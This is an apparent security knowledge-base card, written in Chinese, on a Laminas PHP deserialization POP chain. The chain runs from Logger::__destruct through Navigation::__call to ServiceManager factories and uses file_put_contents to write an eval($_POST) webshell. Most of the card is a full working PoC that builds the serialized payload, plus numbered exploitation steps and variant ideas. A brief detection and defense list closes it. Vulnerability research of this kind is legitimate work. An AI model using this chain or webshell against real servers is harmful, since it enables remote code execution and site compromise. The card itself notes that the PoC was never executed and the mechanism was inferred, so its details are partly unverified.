---
id: web-php-deserialization-laminas-log-navigation-servicemanager-filewrite-webshell
title: Laminas 反序列化 POP 链：Logger __destruct 经 Navigation __call 与 ServiceManager factories 调用 file_put_contents 写 webshell
type: scenario
domain: web
path: web/php/deserialization
technique: laminas-navigation-servicemanager-factory-filewrite-pop-chain
tags:
- php
- deserialization
- pop-chain
- laminas
- zend-framework
- servicemanager
- file-write
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
affected_versions: laminas/laminas-log versions prior to 2.11
verification:
  verified_by: verifier-V955
  verified_at: '2026-11-18T05:41:27+08:00'
  notes: 已对照原文2.4.1与图18核对：卡内PoC与原文exp逐行一致（Navigation.plugins=ServiceManager、container=Text\Table\Table、resolvedAliases shutdown=>PHP代码串、factories[代码串]=file_put_contents、creationContext=exp.php、factories[shutdown]=true）。原文未给调用栈与运行结果，中间机制按对象图与组件源码语义还原，confidence medium 保留；affected_versions按原文标注。未实际执行PoC。
url: /docs/web/php/deserialization/web-php-deserialization-laminas-log-navigation-servicemanager-filewrite-webshell/
draft: false
kb_aliases:
- Laminas 第二条写 shell 链
- Laminas\View\Helper\Navigation __call
- Laminas ServiceManager factories file_put_contents
- Logger writers Navigation
- Laminas 反序列化写文件
---

## 一句话结论

Laminas 中 `Laminas\Log\Logger::__destruct()` 遍历 `writers` 并调用每个元素的 `shutdown()`。把 writer 设为 `Laminas\View\Helper\Navigation`，其 `__call` 会把未知方法转发给 plugin manager；把 `plugins` 设为 `ServiceManager`，并利用 `resolvedAliases` 将 `shutdown` 解析为一段 PHP 代码串、`factories` 将该代码串映射为 `file_put_contents`、`creationContext` 设为目标文件路径，ServiceManager 就会以工厂形式调用 `file_put_contents(creationContext, 代码串)`，把 `<?php eval($_POST["aa"]);?>` 写入可控文件，形成 webshell。

## 原理

- **入口**：`Laminas\Log\Logger::__destruct()` 对 `$this->writers` 逐个执行 `$writer->shutdown();`（try/catch 只捕获 `Exception`）。
- **第一跳**：writer 为 `Laminas\View\Helper\Navigation` 时没有 `shutdown` 方法，触发其 `__call($method, $arguments)`。laminas-view 的 Helper 采用插件代理模式，`__call` 会把方法名交给 `plugin($method)`，后者等价于 `getPluginManager()->get($name, $options)`；`plugins` 属性未被强制类型校验，可反序列化成任意带 `get()` 的对象。
- **第二跳**：`Laminas\ServiceManager\ServiceManager` 的 `get($name)` 先按 `resolvedAliases` 做别名解析，再按 `factories` 取出工厂 callable 并以 `($container, $resolvedName, $options)` 的形式调用。构造数据：
  - `resolvedAliases = ['shutdown' => '<?php eval($_POST["aa"]);?>']`：把请求名 `shutdown` 解析成一段 PHP 代码串；
  - `factories['<?php eval($_POST["aa"]);?>'] = 'file_put_contents'`：把解析后的名字映射为文件写入函数；
  - `creationContext = 'exp.php'`：作为工厂调用的容器参数，即写入的文件名。
- **结果**：`get('shutdown')` 最终执行 `file_put_contents('exp.php', '<?php eval($_POST["aa"]);?>')`，把一句话写入可控路径；目标文件被访问或 include 时执行 `eval`，POST 参数 `aa` 即代码入口。
- **辅助属性**：exp 中同时把 `Navigation.container` 设为空的 `Laminas\Text\Table\Table` 对象、`injected = []`，以及 `ServiceManager.services = []`、`factories['shutdown'] = true`，用于满足组件内部对 container/service 状态的依赖；这些字段的具体消费位置未在文章调用栈中展开。
- **验证程度**：该链只给出了完整 exp 代码，没有给出调用栈或运行截图；上述中间机制是按 exp 对象图与组件源码语义还原，标记为 medium 置信度。

## 触发条件

- 目标安装 `laminas/laminas-log`（文章整节标注受影响为低于 2.11 的版本），且环境中存在 `laminas/laminas-view`（Navigation）、`laminas/laminas-servicemanager`、`laminas/laminas-text`（laminas-mvc-skeleton 默认依赖链）。
- 存在可控的 `unserialize()` 入口。
- `creationContext` 指向的目录对 PHP 进程可写，且写入的文件能被访问或 include。

## 利用步骤

1. 确认组件与反序列化入口，选择可访问的写入路径（如站点根 `exp.php`）。
2. 构造对象图：`Logger._writers = [Navigation]`；Navigation 的 `plugins = ServiceManager`、`container = Table`；ServiceManager 按 PoC 设置 `creationContext`、`resolvedAliases`、`factories`。
3. `base64_encode(serialize(...))` 后提交，触发析构与文件写入。
4. 访问写入的 `exp.php`，POST `aa=phpinfo();` 验证代码执行；测试后删除文件。

## PoC

```php
<?php
namespace Laminas\Log;
class Logger {
    protected $writers;
    public function __construct() {
        $a = new \Laminas\View\Helper\Navigation();
        $this->writers = [$a];
    }
}
namespace Laminas\View\Helper;
class Navigation {
    protected $container;
    protected $plugins;
    protected $injected = [];
    public function __construct() {
        $this->plugins = new \Laminas\ServiceManager\ServiceManager();
        $this->container = new \Laminas\Text\Table\Table();
    }
}
namespace Laminas\ServiceManager;
class ServiceManager {
    protected $factories = [];
    private $resolvedAliases = [];
    protected $creationContext;
    protected $services = [];
    public function __construct() {
        $this->creationContext = "exp.php";
        $this->resolvedAliases = ["shutdown" => '<?php eval($_POST["aa"]);?>'];
        $this->factories['<?php eval($_POST["aa"]);?>'] = 'file_put_contents';
        $this->factories['shutdown'] = true;
    }
}
namespace Laminas\Text\Table;
class Table {}

namespace {
    $a = new \Laminas\Log\Logger();
    echo base64_encode(serialize($a));
}
```

## 变体与关联

- 同入口、经 Mail/PhpRenderer/ComponentInstaller 的写配置 getshell 链见 [[web-php-deserialization-laminas-log-phprenderer-call-helper-rce-webshell]]；两条链共享 `Logger::__destruct → writers.shutdown()` 前缀，从这里分叉到不同中间 gadget。
- ZF1 的同入口写 shell 链见 [[web-php-deserialization-zf1-log-yaml-codegenerator-webshell-write]]。
- 变体：`resolvedAliases` 解析出的名字与 `factories` 的键一致即可，写入内容可换成任意 PHP 代码；`file_put_contents` 也可替换为其他两参/三参工厂函数，形成不同危害。
- 关联思路：`ServiceManager` 的 factories 本质是把可控字符串当 callable 调用，与 `call_user_func` 数组 callable 属同类"可变函数"滥用，见 [[web-php-rce-create-function-callback-gadget]] 的变体讨论。

## 检测与防御

- 防御：避免对不可信数据 `unserialize()`（JSON 或 `allowed_classes` 白名单）；升级 laminas 相关组件并关注公告（文章标注受影响区间为低于 2.11）。
- 防御：Web 目录禁止 PHP 进程写入；`ServiceManager`/`Navigation` 等属性增加类型约束；限制应用账号文件权限。
- 检测：请求中出现 PHP 序列化串；站点目录新增可写文件或出现含 `eval`/`base64_decode` 的脚本；调用栈出现 `Laminas\View\Helper\Navigation::__call` 或 `ServiceManager::get/doCreate`；文件完整性监控告警。
- 加固：`disable_functions` 与 WAF 规则覆盖序列化数据特征；生产环境移除开发/模板依赖中不必要的组件。
